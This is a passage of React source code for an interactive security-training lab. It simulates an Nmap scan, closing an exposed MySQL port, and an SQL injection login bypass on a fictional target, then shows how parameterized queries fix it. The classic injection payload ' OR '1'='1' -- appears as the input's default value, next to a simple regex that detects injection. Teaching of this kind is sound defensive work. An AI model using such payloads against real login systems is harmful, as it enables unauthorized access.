          <div className="bg-slate-950 border border-slate-800 rounded-xl p-3 font-mono text-[11px] text-slate-300">
            {iamLeastPrivilege
              ? 'Policy: Allow ["s3:GetObject"] on "arn:aws:s3:::app-uploads/*"'
              : 'Policy: Allow ["*"] on "*" (Full Cloud Admin)'}
          </div>

          <button
            onClick={testIamEscalation}
            className="w-full py-2.5 px-4 rounded-xl bg-amber-500 hover:bg-amber-400 text-slate-950 font-bold text-xs sm:text-sm"
          >
            Simulate Compromised Key: rds:DeleteDBInstance
          </button>

          {iamTestResult !== 'idle' && (
            <div
              className={`p-3 rounded-xl border text-xs ${
                iamTestResult === 'blocked'
                  ? 'bg-emerald-950/30 border-emerald-500/40 text-emerald-200'
                  : 'bg-rose-950/30 border-rose-500/40 text-rose-200'
              }`}
            >
              {iamTestResult === 'blocked'
                ? 'Implicit Deny — IAM Least Privilege blocked rds:DeleteDBInstance! Blast radius contained.'
                : 'CRITICAL — Over-privileged web app key deleted the production database!'}
            </div>
          )}
        </div>
      </div>
    </div>
  );
}

// ============================================================================
// LAB 06 (NEW): PENETRATION TESTING & ETHICAL HACKING
// ============================================================================

function LabSixPenetrationTesting({
  progress,
  onMarkProgress
}: {
  progress: LabCompletionState;
  onMarkProgress: (key: keyof LabCompletionState) => void;
}) {
  const [scanComplete, setScanComplete] = useState<boolean>(false);
  const [port3306Closed, setPort3306Closed] = useState<boolean>(false);

  const [loginInput, setLoginInput] = useState<string>("admin' OR '1'='1' --");
  const [preparedStatements, setPreparedStatements] = useState<boolean>(false);
  const [sqliResult, setSqliResult] = useState<'idle' | 'bypassed' | 'blocked'>('idle');

  const runSqliTest = () => {
    const looksLikeSqli = /('|--|\bOR\b|\bUNION\b|=)/i.test(loginInput);
    if (!preparedStatements && looksLikeSqli) {
      setSqliResult('bypassed');
    } else {
      setSqliResult('blocked');
      if (preparedStatements) {
        onMarkProgress('m6SqlPatched');
      }
    }
  };

  const toggleFirewallPort = () => {
    const next = !port3306Closed;
    setPort3306Closed(next);
    if (next) {
      onMarkProgress('m6PortClosed');
    }
  };

  return (
    <div className="space-y-6">
      <LabHeaderCard
        badge="Lab 06 // Ethical Hacking & Penetration Testing"
        title="Penetration Testing Lifecycle: Recon → Exploit → Remediation"
        subtitle="Walk through an authorized ethical hack against target.auth-lab.local: scan open ports, test a classic SQL Injection login bypass, and patch both vulnerabilities."
        steps={[
          'Run the Nmap Port Scan & close exposed MySQL Port 3306',
          'Test the SQL Injection payload to see how string concatenation breaks',
          'Enable "Parameterized Queries" and re-test to verify the patch'
        ]}
        objectives={[
          { label: 'Close exposed database port 3306', done: progress.m6PortClosed },
          { label: 'Patch SQL Injection with Parameterized Queries', done: progress.m6SqlPatched }
        ]}
      />

      {/* INTERACTIVE SVG 4-STAGE PENTEST PIPELINE */}
      <div className="bg-slate-900 border border-slate-800 rounded-2xl p-4">
        <div className="text-[11px] font-mono uppercase tracking-wider text-slate-400 mb-2">
          Ethical Hacking &amp; Remediation Pipeline
        </div>
        <svg viewBox="0 0 860 145" className="w-full h-auto max-h-40 select-none">
          {/* Stage 1: Recon */}
          <rect
            x="16"
            y="24"
            width="185"
            height="95"
            rx="12"
            fill={scanComplete ? '#06281e' : '#0f172a'}
            stroke={scanComplete ? '#10b981' : '#38bdf8'}
            strokeWidth="1.5"
          />
          <text x="108" y="52" textAnchor="middle" fill="#7dd3fc" fontSize="11" fontWeight="bold" fontFamily="monospace">
            1. RECON (NMAP)
          </text>
          <text x="108" y="74" textAnchor="middle" fill="#e2e8f0" fontSize="10" fontFamily="monospace">
            {scanComplete ? 'Ports 80, 3306 Found' : 'Ready to Scan'}
          </text>
          <text x="108" y="94" textAnchor="middle" fill="#94a3b8" fontSize="9" fontFamily="monospace">
            target.auth-lab.local
          </text>

          <line x1="201" y1="71" x2="232" y2="71" stroke="#64748b" strokeWidth="2" />

          {/* Stage 2: Vulnerability Scan */}
          <rect
            x="236"
            y="24"
            width="185"
            height="95"
            rx="12"
            fill={port3306Closed ? '#06281e' : '#23101c'}
            stroke={port3306Closed ? '#10b981' : '#f43f5e'}
            strokeWidth="1.5"
          />
          <text x="328" y="52" textAnchor="middle" fill="#fda4af" fontSize="11" fontWeight="bold" fontFamily="monospace">
            2. ATTACK SURFACE
          </text>
          <text
            x="328"
            y="74"
            textAnchor="middle"
            fill={port3306Closed ? '#34d399' : '#f43f5e'}
            fontSize="10"
            fontWeight="bold"
            fontFamily="monospace"
          >
            {port3306Closed ? 'Port 3306: FILTERED ✓' : 'Port 3306: EXPOSED!'}
          </text>
          <text x="328" y="94" textAnchor="middle" fill="#94a3b8" fontSize="9" fontFamily="monospace">
            MySQL Direct Access
          </text>

          <line x1="421" y1="71" x2="452" y2="71" stroke="#64748b" strokeWidth="2" />

          {/* Stage 3: SQLi Exploit */}
          <rect
            x="456"
            y="24"
            width="185"
            height="95"
            rx="12"
            fill={preparedStatements ? '#06281e' : '#23101c'}
            stroke={preparedStatements ? '#10b981' : '#f59e0b'}
            strokeWidth="1.5"
          />
          <text x="548" y="52" textAnchor="middle" fill="#fcd34d" fontSize="11" fontWeight="bold" fontFamily="monospace">
            3. WEB EXPLOIT TEST
          </text>
          <text
            x="548"
            y="74"
            textAnchor="middle"
            fill={preparedStatements ? '#34d399' : '#f59e0b'}
            fontSize="10"
            fontWeight="bold"
            fontFamily="monospace"
          >
            {preparedStatements ? 'SQLi Neutralized ✓' : 'SQLi Injectable'}
          </text>
          <text x="548" y="94" textAnchor="middle" fill="#94a3b8" fontSize="9" fontFamily="monospace">
            ' OR '1'='1' --
          </text>

          <line x1="641" y1="71" x2="672" y2="71" stroke="#64748b" strokeWidth="2" />

          {/* Stage 4: Verified Secure */}
          <rect
            x="676"
            y="24"
            width="168"
            height="95"
            rx="12"
            fill={port3306Closed && preparedStatements ? '#06281e' : '#0f172a'}
            stroke={port3306Closed && preparedStatements ? '#10b981' : '#475569'}
            strokeWidth="1.5"
          />
          <text x="760" y="52" textAnchor="middle" fill="#6ee7b7" fontSize="11" fontWeight="bold" fontFamily="monospace">
            4. REMEDIATION
          </text>
          <text
            x="760"
            y="76"
            textAnchor="middle"
            fill={port3306Closed && preparedStatements ? '#10b981' : '#94a3b8'}
            fontSize="10"
            fontWeight="bold"
            fontFamily="monospace"
          >
            {port3306Closed && preparedStatements ? 'ALL PATCHED ✓' : 'Pending Fixes'}
          </text>
        </svg>
      </div>

      {/* TWO PENTEST WORKBENCH CARDS */}
      <div className="grid grid-cols-1 lg:grid-cols-12 gap-6">
        {/* Left: Stage 1 & 2 Port Scanner & Firewall */}
        <div className="lg:col-span-5 bg-slate-900 border border-slate-800 rounded-2xl p-5 space-y-4">
          <div className="flex items-center justify-between">
            <h3 className="font-bold text-base text-white flex items-center gap-2">
              <Search className="w-4 h-4 text-cyan-400" />
              Stage 1: Nmap Port Recon
            </h3>
            <button
              onClick={() => setScanComplete(true)}
              className="px-3 py-1.5 rounded-lg bg-cyan-500 hover:bg-cyan-400 text-slate-950 font-bold text-xs"
            >
              Run Port Scan
            </button>
          </div>

          <div className="bg-slate-950 border border-slate-800 rounded-xl p-3 font-mono text-xs space-y-2">
            <div className="text-slate-500">$ nmap -sV target.auth-lab.local</div>
            {!scanComplete ? (
              <div className="text-slate-400 py-4 text-center">Click "Run Port Scan" to discover services.</div>
            ) : (
              <div className="space-y-1.5">
                <div className="flex justify-between text-slate-300">
                  <span>22/tcp  OPEN  OpenSSH 9.6</span>
                  <span className="text-emerald-400">Key-Only</span>
                </div>
                <div className="flex justify-between text-slate-300">
                  <span>443/tcp OPEN  HTTPS Web App</span>
                  <span className="text-cyan-400">Public</span>
                </div>
                <div className="flex justify-between items-center pt-1 border-t border-slate-800">
                  <span className={port3306Closed ? 'text-emerald-400' : 'text-rose-400 font-bold'}>
                    3306/tcp {port3306Closed ? 'FILTERED (Safe)' : 'OPEN MySQL 8.0!'}
                  </span>
                  <button
                    onClick={toggleFirewallPort}
                    className={`px-2 py-0.5 rounded text-[11px] font-bold ${
                      port3306Closed
                        ? 'bg-emerald-500/20 text-emerald-300 border border-emerald-500/40'
                        : 'bg-rose-500/20 text-rose-300 border border-rose-500/40'
                    }`}
                  >
                    {port3306Closed ? 'Port Closed ✓' : 'Block Port 3306'}
                  </button>
                </div>
              </div>
            )}
          </div>

          <p className="text-xs text-slate-400">
            Databases should never listen directly on the public internet. Restrict port 3306 to internal VPC subnets only.
          </p>
        </div>

        {/* Right: Stage 2 & 3 SQL Injection & Patch */}
        <div className="lg:col-span-7 bg-slate-900 border border-slate-800 rounded-2xl p-5 space-y-4">
          <div className="flex flex-wrap items-center justify-between gap-2">
            <h3 className="font-bold text-base text-white flex items-center gap-2">
              <Wrench className="w-4 h-4 text-amber-400" />
              Stage 2: SQL Injection Exploit &amp; Code Patch
            </h3>
            <button
              onClick={() => {
                setPreparedStatements(!preparedStatements);
                setSqliResult('idle');
              }}
              className={`px-3 py-1 rounded-lg font-mono text-xs font-bold ${
                preparedStatements
                  ? 'bg-emerald-500/20 text-emerald-300 border border-emerald-500/40'
                  : 'bg-rose-500/20 text-rose-300 border border-rose-500/40'
              }`}
            >
              {preparedStatements ? 'Parameterized Queries: ON' : 'Unsafe String SQL: ON'}
            </button>
          </div>

          <div className="space-y-1.5">
            <label className="text-xs text-slate-400 font-semibold">Username Input Payload:</label>
            <input
              type="text"
              value={loginInput}
              onChange={(e) => {
                setLoginInput(e.target.value);
                setSqliResult('idle');
              }}
              className="w-full bg-slate-950 border border-slate-700 rounded-xl px-3.5 py-2 font-mono text-xs text-amber-300 outline-none"
            />
          </div>

          {/* Live SQL Query Preview */}
          <div className="bg-slate-950 border border-slate-800 rounded-xl p-3 font-mono text-xs space-y-1">
            <div className="text-[10px] uppercase text-slate-500">Executed Backend SQL Query:</div>
            {preparedStatements ? (
              <div className="text-emerald-300">
                SELECT * FROM users WHERE username = <span className="text-cyan-300">$1</span>;{' '}
                <span className="text-slate-400">// $1 treated strictly as literal text</span>
              </div>
            ) : (
              <div className="text-rose-300 break-all">
                SELECT * FROM users WHERE username = &apos;<span className="underline font-bold">{loginInput}</span>&apos;;
              </div>
            )}
          </div>

          <button
            onClick={runSqliTest}
            className="w-full py-2.5 px-4 rounded-xl bg-amber-500 hover:bg-amber-400 text-slate-950 font-bold text-xs sm:text-sm flex items-center justify-center gap-2"
          >
            <Bug className="w-4 h-4" />
            Submit Payload to Login Endpoint
          </button>

          {sqliResult !== 'idle' && (
            <div
              className={`p-3 rounded-xl border text-xs ${
                sqliResult === 'blocked'
                  ? 'bg-emerald-950/30 border-emerald-500/40 text-emerald-200'
                  : 'bg-rose-950/30 border-rose-500/40 text-rose-200'
              }`}
            >
              {sqliResult === 'blocked'
                ? 'Login Failed (401) — Parameterized query treated the SQL symbols as harmless plain text!'
                : 'BYPASSED (200 OK) — Injected \'1\'=\'1\' made the WHERE clause always true, logging you in as Admin!'}
            </div>
          )}
        </div>
      </div>
    </div>
  );
}